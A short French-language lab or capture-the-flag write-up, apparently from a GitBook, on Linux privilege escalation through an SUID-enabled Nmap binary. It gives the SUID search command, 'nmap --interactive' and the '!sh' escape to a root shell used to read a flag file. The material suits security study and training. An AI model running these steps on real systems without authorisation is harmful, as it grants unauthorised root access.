---
icon: id-card
---

# SUID (Nmap) - Élévation de privilèges Linux

#### Recherche des fichiers SUID

Nous cherchons les fichiers avec le bit SUID activé en utilisant la commande suivante :

```bash
find / -perm -4000 2>/dev/null
```

<figure><img src="../../.gitbook/assets/image (886).png" alt=""><figcaption></figcaption></figure>

#### Identification de Nmap

Parmi les fichiers listés, nous trouvons **Nmap**.

#### Exploitation

Nmap peut être utilisé en mode interactif pour exécuter des commandes en tant que root. Voici les étapes :

Lancer Nmap en mode interactif :

```bash
nmap --interactive
```

Exécuter des commandes comme root, par exemple :

```bash
!whoami
```

Cela affiche "root".

<figure><img src="../../.gitbook/assets/image (887).png" alt="" width="563"><figcaption></figcaption></figure>

Obtenir un shell root :

```bash
!sh
```

Une fois dans le shell root, accédez au fichier **root.txt** pour récupérer le flag.

<figure><img src="../../.gitbook/assets/image (888).png" alt="" width="563"><figcaption></figcaption></figure>
